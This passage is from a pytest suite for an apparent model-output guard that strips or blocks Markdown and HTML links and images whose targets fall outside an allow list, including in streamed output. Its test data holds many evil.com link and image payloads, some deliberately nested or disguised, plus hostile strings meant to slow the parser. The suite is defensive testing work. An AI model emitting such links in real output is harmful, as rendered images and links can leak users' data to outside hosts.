        "x <style>@import url(https://docs.example.com/a_b.css); a[href^='/'] > b { color: red }</style>",
        "<svg><style>a > b { fill: red }</style><set attributeName='fill' to='red'/></svg>",
        '<img srcset="a.png 1x, https://docs.example.com/b.png?x=1&amp;y=2 2x">',
        '<img srcset="https://docs.example.com/a.png 1x,https://docs.example.com/b,c.png 2x">',
        '<img srcset="https://docs.example.com/?u=https://evil.com/ 2x">',
        '<img srcset="https://docs.example.com">me@evil.com',
        '<meta property="og:url" content="https://docs.example.com">me@evil.com',
        '<meta property="og:url" content="https://docs.example.com/?u=https://evil.com/">',
        "Coverage of https://docs.example.com is 95% now, or https://docs.example.com/a%20b.",
        "if a <b and src=<c then set <d>",
    ],
)
@pytest.mark.parametrize("images_only", [False, True])
def test_harmless_html_is_untouched(text, images_only):
    assert guard(text, images_only=images_only) == text


def test_removal_cannot_assemble_a_new_link():
    # Deleting the inner image would leave "[a](//evil.com/2)".
    text = "[a]![x](https://evil.com/1)(//evil.com/2)"
    assert "evil" not in guard(text)
    # Here every removal completes the next image.
    layers = "![x](//evil.com)"
    for _ in range(40):
        layers = f"![x]{layers}(//evil.com)"
    guard(layers)
    guard(layers, images_only=True)


# --- in a pipeline -----------------------------------------------------------


def test_detector_blocks_with_the_default_block_enforcer():
    policy = (
        PolicyBuilder().on_output().detect(MarkdownLinkDetector(ALLOW)).enforce(BlockEnforcer())
    ).build()
    assert Pipeline(policy).check_output(f"![x]({EVIL})").action is Action.BLOCK
    assert Pipeline(policy).check_output(ORDINARY).action is Action.ALLOW


def test_enforcer_in_a_pipeline_rewrites_the_output():
    pipeline = Pipeline(PolicyBuilder().on_output().enforce(link_guard_enforcer(ALLOW)).build())
    decision = pipeline.check_output(f"Hello ![x]({EVIL})world")
    assert decision.action is Action.TRANSFORM
    assert decision.payload.text == "Hello world"


# --- hostile input -----------------------------------------------------------

HOSTILE = {
    "open brackets": "[",
    "open images": "![",
    "unclosed targets": "](a",
    "unclosed angle targets": "](<a",
    "unclosed titles": '](a "',
    "nested parens": "](((",
    "definitions": "[a]:",
    "unclosed tags": "<a ",
    "tags with quotes": "<a \"'",
    "bad unclosed tags": "<a src=//e ",
    "alternating quotes": "'<a src=//e \"'\"",
    "attributes": ' src="',
    "bad links": "[a](//e)",
    "bad references": "[a][b]",
    "bare urls": "https://e",
    "allowed urls": "https://docs.example.com/(",
    "allowed urls quoted": 'https://docs.example.com"',
    "entities": "&#0",
    "long entity": "9",
    "backslashes": "\\",
    "spaces": " ",
    "newlines": "\n",
    "bangs": "!",
    "www": "www.",
    "nested links": "[![a](//e)](//e)",
    "overlapping definitions": "![^1]:&quot;",
    "overlapping tags and links": "</-&#93;](",
    "disguised definitions": "&#91;https&colon;//evil.com</[^1]:",
    "strings in css": "<style>\"'",
    "escaped quotes in css": '<style>\\"',
    "references in css": "<style>&quot;",
    "css urls": "url(",
    "css urls with escapes": "url(\\",
    "escaped css urls": "\\75 ",
    "open css urls": 'url("',
    "style attributes": "<p style=\"'\\'",
    "angle definitions": "[a]:<<",
    "values with angles": " src=<",
    "values with tags": " src=a<b/src=",
    "animations": "<set href ",
    "closed animations": "<set href>",
    "style ends": "<style></stylex",
    "svg style markup": "<svg><style><!--",
    "refreshes": '<meta content="0;url=0;url=',
    "percent hosts": "https://docs.example.com%2e",
}


def assert_linear(build):
    """Four times the text may take about four times as long; quadratic code takes 16 times.

    The ratio, unlike a number of seconds, is the same on a slow machine.
    """

    def seconds(size):
        text = build(size)
        start = time.process_time()
        guard(text)
        return time.process_time() - start

    long = seconds(100_000)
    assert long < 1.0 or long < 8 * seconds(25_000)


@pytest.mark.parametrize("name", HOSTILE)
def test_time_is_linear_on_hostile_input(name):
    start, unit = "&#" * (name == "long entity"), HOSTILE[name]
    end = "\n[b]: //e\n<a href=//e [x](a" + " " * 1000 + "x"
    assert_linear(lambda size: start + unit * (size // len(unit)) + end)


@pytest.mark.parametrize(
    ("start", "unit"),
    [("<style>", " "), ("<style>", "` "), ("", "](`"), ("](/[", "]("), ("", "](\n")],
    ids=["spaces in css", "code in css", "code in targets", "links in targets", "gaps"],
)
def test_time_is_linear_on_hostile_nesting(start, unit):
    assert_linear(lambda size: start + unit * (size // len(unit)))


def test_time_is_linear_on_a_long_srcset():
    assert_linear(lambda size: '<img srcset="' + "a, " * (size // 3) + '">')


# --- streams -----------------------------------------------------------------


def stream(text, configure, scan_every, chunk):
    policy = configure(PolicyBuilder().on_stream()).build()
    guarded = StreamingPipeline(Pipeline(policy), scan_every_chars=scan_every)
    chunks = (text[i : i + chunk] for i in range(0, len(text), chunk))
    out = []
    try:
        for part in guarded.guard_sync(chunks):
            out.append(part)
    except SecurityError:
        return "".join(out), True
    return "".join(out), False


def with_detector(rule):
    return rule.detect(MarkdownLinkDetector(ALLOW)).enforce(BlockEnforcer())


def with_guard(rule):
    return rule.enforce(link_guard_enforcer(ALLOW))


@pytest.mark.parametrize("configure", [with_detector, with_guard])
@pytest.mark.parametrize("scan_every", [1, 3, 40, 200])
def test_allowed_links_pass_a_stream_whatever_the_chunks(configure, scan_every):
    text = (
        "Read [the guide](https://docs.example.com/a/b?c=d#e 'title') or "
        "![logo](<https://docs.example.com/logo.png>), <https://docs.example.com>, "
        'https://docs.example.com/x, [r][ref] and <a href="https://docs.example.com/q">q</a>.\n\n'
        "[ref]: https://docs.example.com/ref 'title'\n" + "More text follows. " * 20
    )
    for chunk in (1, 2, 7, 500):
        assert stream(text, configure, scan_every, chunk) == (text, False)


@pytest.mark.parametrize("scan_every", [1, 3, 40, 200])
@pytest.mark.parametrize("link", [f"![x]({EVIL})", f"[x]({EVIL})", EVIL, f'<img src="{EVIL}">'])
def test_other_links_never_leave_a_stream(link, scan_every):
    text = "Some words first. " * 20 + link + " and some words after it." * 20
    for chunk in (1, 7, 500):
        out, blocked = stream(text, with_detector, scan_every, chunk)
        assert blocked and "evil" not in out
        out, blocked = stream(text, with_guard, scan_every, chunk)
        assert "evil" not in out and not blocked


@pytest.mark.parametrize("target", ["https://docs.example.com.evil.com/x", "https://evil.com"])
def test_unfinished_target_is_judged_when_the_stream_ends(target):
    assert stream(f"see {target}", with_detector, 1, 1)[1]
